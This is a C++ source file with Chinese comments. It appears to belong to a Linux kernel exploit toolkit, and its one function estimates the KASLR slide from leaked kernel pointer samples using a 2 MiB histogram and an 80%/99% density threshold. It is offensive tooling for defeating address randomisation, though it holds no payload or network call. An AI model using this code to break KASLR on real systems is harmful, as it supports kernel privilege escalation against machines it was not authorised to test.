#include <algorithm>
#include "../tools.h"
#include <cstdint>
#include <iomanip>
#include <vector>
#include "leak.h"
#include "../const.h"
using std::cout;
// 直方图
void slide_from_samples(Print &print) {
    std::sort(kaddr.begin(), kaddr.end());

    unsigned long unit = 2*1024*1024; //kaslr 以 2MiB 为单位
    unsigned long base = kaddr[0] / unit * unit;//最低地址向下对齐2MiB
    std::vector<std::pair<unsigned long, unsigned long>> hist;//<左端点，数量>
    {
        int i = 0;
        for (auto &e: kaddr) {
            while (e >= base+unit*(i+1)) {
                ++i;
            }

            bool found = false;
            for (auto &p: hist) {
                if (p.first == base + unit*i) {
                    ++p.second;
                    found = true;
                    break;
                }
            }
            if (!found) {
                hist.emplace_back(base+unit*i, 1);
            }
        }
    }

    // print("hist元素个数(有效区间数)：",hist.size());
    if (hist.empty()) {
        print("直方图没有数据");
        exit(1);
    }
    {
        unsigned long long sum = 0;
        for (auto &[x1, x2]: hist) {
            sum += x2;
        }
        if (sum != kaddr.size()) {
            print("总指针数/kaddr.size(应相等) ",sum," ",kaddr.size()," 代码有bug");
            exit(1);
        }
        // print("前",std::min((size_t)5, hist.size()),"个候选slide (2MiB取整)：");
        // for (int i = 0; i < 5 && i < hist.size(); ++i) {
        //     auto per = hist[i].second*100 / kaddr.size();
        //     unsigned long addr = (hist[i].first - LINK_TEXT) / 1024UL / 1024UL ;
        //     print(addr,"MiB 占比",per,"%");
        // }
    }
    //筛掉非_text指针：_text指针的[左端点，左端点+64MiB)必然包含几乎所有采样；非_text离群，反之；
    //取第一个99%的桶，如果没有取80%，再没有说明采样信息不足，终止程序
    unsigned long p99_slide = 0, p80_slide = 0;
    cout << std::fixed << std::setprecision(3);
    print("所有桶 [左端点，左端点+64MiB) 占比：");
    for (int i = 0; i < hist.size(); i++) {
        auto &[x, y] = hist[i];
        unsigned long cnt = 0;
        {
            int j = i; unsigned long lft = x;
            while (j < hist.size() && lft < x + 32*unit) {
                cnt += hist[j].second;
                ++j; lft = hist[j].first;
            }
        }
        unsigned long slide_now = (x + LINK_TEXTOFF - LINK_TEXT) / 1024 / 1024;
        double per = cnt * 100.0 / kaddr.size();
        cout << slide_now << "MiB " << per << "% | ";
        if (p99_slide == 0 && per > 99.0) p99_slide = x + LINK_TEXTOFF - LINK_TEXT;
        if (p80_slide == 0 && per > 80.0) p80_slide = x + LINK_TEXTOFF - LINK_TEXT;
    }
    cout << '\n';

    //没有99%/80%的桶
    if (p99_slide == 0) {
        if (p80_slide == 0) {
            print("没找到占比符合80%以上的桶，泄露失败");
            exit(1);
        }
        else {
            slide = p80_slide;
            print("警告：仅找到符合80%占比的桶，警惕是否为离群点");
        }
    }
    else slide = p99_slide;

    print("slide≈",slide >> 30," GiB (",ultohex(slide,true)," B)");
    //重要保险
    if ((slide & 0x1FFFFFULL) - LINK_TEXTOFF != 0) {
        print("slide - LINK_TEXTOFF 不是 2MiB 对齐 ⇒ 候选不可信");
        exit(1);
    }
    if ((slide < MIN_SLIDE || slide >= MAX_SLIDE) && slide != 0) {
        print("slide 不在 [64G,192G) 且 ≠ 0 ⇒ 候选不可信");
        exit(1);
    }
}